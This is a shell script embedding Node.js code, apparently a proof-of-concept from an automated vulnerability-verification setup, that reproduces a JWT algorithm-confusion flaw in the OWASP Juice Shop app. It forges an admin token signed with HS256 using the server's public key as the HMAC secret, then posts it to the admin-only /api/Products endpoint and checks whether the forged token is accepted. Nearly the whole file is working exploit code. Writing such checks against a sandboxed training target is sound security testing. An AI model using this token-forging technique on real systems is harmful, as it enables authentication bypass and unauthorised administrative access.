#!/bin/sh
# ralph-poc-in: app
#
# G17 / A03 + A07: known advisory reachable — jws 0.2.6 + jsonwebtoken 0.4.0/0.1.0 +
# express-jwt 0.1.3 algorithm-confusion (GHSA-gjcw-v447-2w7q, GHSA-c7hr-j4mj-j2w6,
# GHSA-6g6m-m6h5-w9gf). The server verifies JWTs with jws.verify(token, publicKey)
# (lib/insecurity.ts:28) and jwt.verify(token, publicKey) (lib/insecurity.ts:43). jws
# picks the algorithm from the TOKEN HEADER (node_modules/jws/index.js:95-101), so a
# token with alg=HS256 is verified as HMAC-SHA256 using the PUBLIC key as the secret
# (node_modules/jwa/index.js:36-41,85-89). The public key is versioned at
# encryptionkeys/jwt.pub, so an attacker can forge a valid admin token without the
# private key and pass the only authorization gate, POST /api/Products (E004, admin-only).
#
# Runs in the app container: uses the app's own installed jws 0.2.6 and the same
# encryptionkeys/jwt.pub the server reads. No private key, no login.
#
# exit 0 = forged token (signed with the public key as HMAC secret) accepted while the
#          unauthenticated baseline is rejected 401 → vulnerability reproduced
# exit 3 = forged token rejected (defense held)
# exit 2 = preparation failure (module/key/base URL missing)
# other  = broken

cd /juice-shop 2>/dev/null || { echo "prep: /juice-shop missing"; exit 2; }

node -e '
(async () => {
  let jws, fs, pub, base;
  try {
    fs  = require("fs");
    jws = require("jws");
    pub = fs.readFileSync("encryptionkeys/jwt.pub", "utf8");
    base = process.env.SANDBOX_BASE_URL || "http://localhost:3000";
    if (!pub || !base) throw new Error("empty key or base url");
  } catch (e) {
    console.error("prep failure:", e && e.message);
    process.exit(2);
  }

  const now = Math.floor(Date.now() / 1000);
  const payload = {
    data: { id: 31337, email: "attacker@evil.test", role: "admin" },
    iat: now,
    exp: now + 3600,
  };
  // Forge with alg=HS256, HMAC secret = the PUBLIC key bytes the server reads.
  const forged = jws.sign({ header: { alg: "HS256", typ: "JWT" }, payload, secret: pub });

  const url = base.replace(/\/$/, "") + "/api/Products";

  let r0, r1, body1;
  try {
    r0 = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ name: "poc-baseline", description: "no auth", price: 1 }),
    });
    r1 = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Authorization": "Bearer " + forged },
      body: JSON.stringify({ name: "forged-" + now, description: "created via RS256->HS256 key confusion", price: 1 }),
    });
    body1 = (await r1.text()).slice(0, 400);
  } catch (e) {
    console.error("request failure:", e && e.message);
    process.exit(2);
  }

  console.log("POST " + url);
  console.log("  [baseline, no Authorization] -> HTTP " + r0.status);
  console.log("  forged HS256 token (signed with public key as HMAC secret):");
  console.log("    " + forged);
  console.log("  [forged Bearer token]        -> HTTP " + r1.status);
  console.log("  response: " + body1);

  if (r0.status === 401 && r1.status >= 200 && r1.status < 300) {
    console.log("VULNERABLE: express-jwt/jsonwebtoken/jws accepted a token forged from the PUBLIC key; admin-only POST /api/Products (E004) bypassed.");
    process.exit(0);
  }
  if (r1.status === 401) {
    console.log("defense held: forged token rejected");
    process.exit(3);
  }
  console.log("unexpected: baseline=" + r0.status + " forged=" + r1.status);
  process.exit(1);
})();
'
